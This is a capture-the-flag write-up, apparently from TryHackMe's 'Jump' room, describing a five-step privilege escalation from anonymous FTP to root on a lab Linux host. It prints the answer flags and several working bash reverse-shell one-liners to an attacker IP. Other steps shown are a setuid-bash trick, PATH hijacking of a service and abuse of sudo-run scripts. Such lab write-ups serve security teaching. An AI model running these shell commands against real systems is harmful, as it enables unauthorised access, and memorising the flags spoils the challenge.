# Jump

Use privilege escalation knowledge to jump from a normal user to root.

## Task 1. Challenge

<img src="images/Jump_1.png" title="" alt="" width="844"/>

You’ve discovered a misconfigured internal automation pipeline running on a Linux server. The system processes recon scripts, development backups, monitoring jobs, and deployment tasks across multiple users. Each stage of the pipeline relies too heavily on the previous one. By abusing these trust boundaries, you must move laterally through the system.

Your objective is to escalate from anonymous access all the way through:

`recon_user → dev_user → monitor_user → ops_user → root`


### Questions

What is the flag found in the recon_user’s home directory?

> THM{5a3f1c92-7b4e-4d91-8c2a-1f6e9b2a4c11}

What is the flag found in the dev_user’s home directory?

> THM{8d2b7a41-3f9c-4e55-b1a2-6c7d9e8f0123}

What is the flag found in the monitor_user’s home directory?

> THM{c1e9a7b3-2d44-4a88-9f7e-3b6c2d5a9f77}

What is the flag found in the ops_user’s home directory?

> THM{f7a2c9d1-6e33-4b55-8d11-9c0a7b2e4d88}

What is the flag found in the root user's home directory?

> THM{2b8e6c4a-1d55-4f90-a3c7-5e9d1b7f6a22}

## Write-Up

### Reconnaisanse

Firstly, scan with nmap: `nmap -sS -A 10.48.168.48`

```
root@ip-10-48-84-252:~# nmap -sS -A 10.48.168.48
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-21 14:53 UTC
Nmap scan report for ip-10-48-168-48.ap-south-1.compute.internal (10.48.168.48)
Host is up (0.00039s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:10.48.84.252
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxrwxrwx    2 115      123          4096 Apr 30  2026 incoming [NSE: writeable]
|_drwxr-xr-x    4 115      123          4096 Jun 09  2026 pub
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 f0:23:96:31:a1:76:c2:5e:37:a9:50:94:35:92:49:a4 (ECDSA)
|_  256 3c:4b:5b:4d:b7:dc:b8:c3:97:a1:04:87:b4:e2:df:24 (ED25519)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.94SVN%E=4%D=12/21%OT=21%CT=1%CU=30148%PV=Y%DS=1%DC=T%G=Y%TM=6B2
OS:93D5A%P=x86_64-pc-linux-gnu)SEQ(SP=107%GCD=1%ISR=10C%TI=Z%CI=Z%TS=A)SEQ(
OS:SP=107%GCD=1%ISR=10C%TI=Z%CI=Z%II=I%TS=A)OPS(O1=M2301ST11NW7%O2=M2301ST1
OS:1NW7%O3=M2301NNT11NW7%O4=M2301ST11NW7%O5=M2301ST11NW7%O6=M2301ST11)WIN(W
OS:1=F4B3%W2=F4B3%W3=F4B3%W4=F4B3%W5=F4B3%W6=F4B3)ECN(R=Y%DF=Y%T=40%W=F507%
OS:O=M2301NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R
OS:=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%
OS:A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=Y%
OS:DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIP
OS:L=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 256/tcp)
HOP RTT     ADDRESS
1   0.41 ms ip-10-48-168-48.ap-south-1.compute.internal (10.48.168.48)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.24 seconds
```

Got a clue! That's anonymous login with ftp.

```
root@ip-10-48-84-252:~# ftp 10.48.168.48
Connected to 10.48.168.48.
220 (vsFTPd 3.0.5)
Name (10.48.168.48:root): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> 
```

Successfully! 

Lets check further:

```
ftp> ls
229 Entering Extended Passive Mode (|||29216|)
150 Here comes the directory listing.
drwxrwxrwx    2 115      123          4096 Apr 30  2026 incoming
drwxr-xr-x    4 115      123          4096 Jun 09  2026 pub
226 Directory send OK.
ftp> cd pub
250 Directory successfully changed.
ftp> ls
229 Entering Extended Passive Mode (|||38165|)
150 Here comes the directory listing.
-rw-r--r--    1 0        0             139 Feb 02  2026 README.txt
drwxr-xr-x    2 115      123          4096 Feb 01  2026 archive
drwxrwxrwx    2 115      123          4096 Feb 01  2026 uploads
```

Read the README.txt

```
ftp> get README.txt -
remote: README.txt
229 Entering Extended Passive Mode (|||60655|)
150 Opening BINARY mode data connection for README.txt (139 bytes).
[ recon pipeline ]

All recon jobs must be placed in incoming/.
Files are processed automatically on arrival.
Invalid formats are ignored.
226 Transfer complete.
139 bytes received in 00:00 (197.01 KiB/s)
```

Notice the message: 

- **All recon jobs must be placed in incoming/.**
- **Files are processed automatically on arrival.**

That means there's a bot or cron that automatically takes files in the `incoming/` and run that files without checking the contents.

Combining with the writable attribute in the `incoming/`.

### PrivEsc to Recon

Listen on a port and put a reverse shell in the `incoming/`

Make a `job.sh` with content:

```
#!/bin/bash
bash -i >& /dev/tcp/10.49.99.64/4444 0>&1
```

Trasfer it to `incoming/` through ftp:

```
ftp> cd incoming
ftp> put job.sh
```

GOT ITTT

```
root@ip-10-48-84-252:~# nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 10.48.168.48 47280
bash: cannot set terminal process group (3706): Inappropriate ioctl for device
bash: no job control in this shell
recon_user@tryhackme-2404:~$ 
```

> THM{5a3f1c92-7b4e-4d91-8c2a-1f6e9b2a4c11}

### PrivEsc to Dev

Check privilege with `id` command, and realize that **recon_user** is in the same group with **dev_user**

```
recon_user@tryhackme-2404:~$ id
id
uid=1001(recon_user) gid=1001(recon_user) groups=1001(recon_user),1002(dev_user),1005(devops)
```

We must use the **pspy** to observe running processes. In the attack machine, install **pspy** and transfer it to target machine: `wget https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64`

```
root@ip-10-49-99-64:~# wget https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64
--2026-12-22 12:42:40--  https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64
...
root@ip-10-49-99-64:~# python -m http.server 8999 
Serving HTTP on 0.0.0.0 port 8999 (http://0.0.0.0:8999/) ...
```

In the target machine, just download it and allocate execute priv to it:

```
recon_user@tryhackme-2404:~$ wget http://10.49.99.64:8999/pspy64 
wget http://10.49.99.64:8999/pspy64
--2026-12-22 12:44:46--  http://10.49.99.64:8999/pspy64
Connecting to 10.49.99.64:8999... connected.
HTTP request sent, awaiting response... 200 OK
.....
recon_user@tryhackme-2404:~$ chmod +x pspy64
chmod +x pspy64
```

after run it, we detect a process that belongs to dev_user:

```
2026/12/22 12:48:01 CMD: UID=1002  PID=2393   | /bin/bash /opt/dev/backup.sh
```

Check permission:

```
recon_user@tryhackme-2404:~$ ls -l /opt/dev/backup.sh
ls -l /opt/dev/backup.sh
-rwxrwxr-x 1 dev_user dev_user 60 Jun  9  2026 /opt/dev/backup.sh
```

Since current user is in the same groups with dev_user, we could edit this script.

Our shell is not stable, so, we must use echo with >> to insert content at the end of line in that script.

```
echo "cp /bin/bash /tmp/dev_bash" >> /opt/dev/backup.sh
echo "chmod 4777 /tmp/dev_bash" >> /opt/dev/backup.sh
```

Once the script run, just run `/tmp/dev_bash -p`

```
recon_user@tryhackme-2404:~$ /tmp/dev_bash -p
/tmp/dev_bash -p
ls
flag.txt
pspy64
shell.sh
whoami
dev_user
```

We are now dev_user

```
cd /home/dev_user
ls
flag.txt
cat flag.txt
THM{8d2b7a41-3f9c-4e55-b1a2-6c7d9e8f0123}
```

BINGOOOOO

> THM{8d2b7a41-3f9c-4e55-b1a2-6c7d9e8f0123}

### PrivEsc to Monitor

With pspy64, we detect a process: 

```
2026/12/22 13:19:51 CMD: UID=1003  PID=4351   | /bin/bash /usr/local/bin/healthcheck 
```

Check permision:

```
recon_user@tryhackme-2404:~$ ls -l /usr/local/bin/healthcheck 
ls -l /usr/local/bin/healthcheck 
-rwxr-xr-x 1 monitor_user monitor_user 98 Apr 29  2026 /usr/local/bin/healthcheck
```

Check the script:

```
recon_user@tryhackme-2404:~$ cat /usr/local/bin/healthcheck 
cat /usr/local/bin/healthcheck 
#!/bin/bash
echo "Running as: $(whoami)"
while true; do
  ps aux | grep -v grep
  sleep 5
done
```

Notice here, the `ps` command was not run with full path. So this is **Path Hijack** vulnerability.

Check for PATH and other variable environment:

```
dev_user@tryhackme-2404:/opt/dev/bin$ systemctl cat healthcheck.service
systemctl cat healthcheck.service
# /etc/systemd/system/healthcheck.service
[Unit]
Description=System Health Check

[Service]
Type=simple
User=monitor_user
Environment=PATH=/opt/dev/bin:/usr/local/bin:/usr/bin
ExecStart=/usr/local/bin/healthcheck
```

So, `/opt/dev/bin` is here!

Edit content:

```
dev_user@tryhackme-2404:/opt/dev/bin$ echo '#!/bin/bash' > ps
echo '#!/bin/bash' > ps
dev_user@tryhackme-2404:/opt/dev/bin$ echo 'bash -i >& /dev/tcp/10.49.99.64/6666 0>&1' >> ps
<o 'bash -i >& /dev/tcp/10.49.99.64/6666 0>&1' >> ps
dev_user@tryhackme-2404:/opt/dev/bin$ chmod +x ps
chmod +x ps
```

Ok got it.

```
root@ip-10-49-99-64:~# nc -lvnp 6666
Listening on 0.0.0.0 6666
Connection received on 10.49.146.205 51244
bash: cannot set terminal process group (601): Inappropriate ioctl for device
bash: no job control in this shell
monitor_user@tryhackme-2404:/$ cat /home/monitor_user/flag.txt
cat /home/monitor_user/flag.txt
THM{c1e9a7b3-2d44-4a88-9f7e-3b6c2d5a9f77}
```

> THM{c1e9a7b3-2d44-4a88-9f7e-3b6c2d5a9f77}

### PrivEsc to ops_user

Examine with `sudo -l`

```
monitor_user@tryhackme-2404:/$ sudo -l
sudo -l
Matching Defaults entries for monitor_user on tryhackme-2404:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty, env_keep+=LESS

User monitor_user may run the following commands on tryhackme-2404:
    (ops_user) NOPASSWD: /usr/local/bin/deploy.sh
```

Check permission and content

```
monitor_user@tryhackme-2404:/$ ls -l /usr/local/bin/deploy.sh
ls -l /usr/local/bin/deploy.sh
-rwxr-xr-x 1 ops_user ops_user 55 Feb  2  2026 /usr/local/bin/deploy.sh
monitor_user@tryhackme-2404:/$ cat /usr/local/bin/deploy.sh 
cat /usr/local/bin/deploy.sh
#!/bin/bash
cd /opt/app 2>/dev/null
./deploy_helper.sh
```

Check permission and content of `/opt/app/deploy_helper.sh`

```
monitor_user@tryhackme-2404:/$ ls /usr/local/bin
ls /usr/local/bin
deploy.sh
healthcheck
monitor_user@tryhackme-2404:/$ ls -l /opt/app/deploy_helper.sh
ls -l /opt/app/deploy_helper.sh
-rwxr-xr-x 1 monitor_user monitor_user 90 Feb  2  2026 /opt/app/deploy_helper.sh
monitor_user@tryhackme-2404:/$ cat /opt/app/deploy_helper.sh
cat /opt/app/deploy_helper.sh
#!/bin/bash
echo "[+] Deploy helper running"
echo "[+] Syncing application files"
sleep 2
```

Ok just modify it.

```
echo "bash -i >& /dev/tcp/10.49.99.64/7779 0>&1" >> /opt/app/deploy_helper.sh
```

Trigger it:

```
monitor_user@tryhackme-2404:/$ sudo -u ops_user /usr/local/bin/deploy.sh
sudo -u ops_user /usr/local/bin/deploy.sh
[+] Deploy helper running
[+] Syncing application files
```

On the listening shell:

```
root@ip-10-49-99-64:~# nc -lvnp 7779
Listening on 0.0.0.0 7779
Connection received on 10.49.146.205 43248
bash: cannot set terminal process group (601): Inappropriate ioctl for device
bash: no job control in this shell
ops_user@tryhackme-2404:/opt/app$ cat /home/ops_user/flag.txt
cat /home/ops_user/flag.txt
THM{f7a2c9d1-6e33-4b55-8d11-9c0a7b2e4d88}
```

> THM{f7a2c9d1-6e33-4b55-8d11-9c0a7b2e4d88}

### PrivEsc to root

Firstly, check `sudo -l`

```
ops_user@tryhackme-2404:/opt/app$ sudo -l
sudo -l
Matching Defaults entries for ops_user on tryhackme-2404:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty, env_keep+=LESS

User ops_user may run the following commands on tryhackme-2404:
    (root) NOPASSWD: /usr/bin/less

ops_user@tryhackme-2404:/opt/app$ ls -l /usr/bin/less
ls -l /usr/bin/less
-rwxr-xr-x 1 root root 194952 Apr 28  2024 /usr/bin/less
```

Just read the flag:

```
ops_user@tryhackme-2404:/opt/app$ sudo /usr/bin/less /root/flag.txt
sudo /usr/bin/less /root/flag.txt
THM{2b8e6c4a-1d55-4f90-a3c7-5e9d1b7f6a22}
```

> THM{2b8e6c4a-1d55-4f90-a3c7-5e9d1b7f6a22}

BINGOOOO

---

11:37 PM, 22/12/2026 * Thv0n9K1nG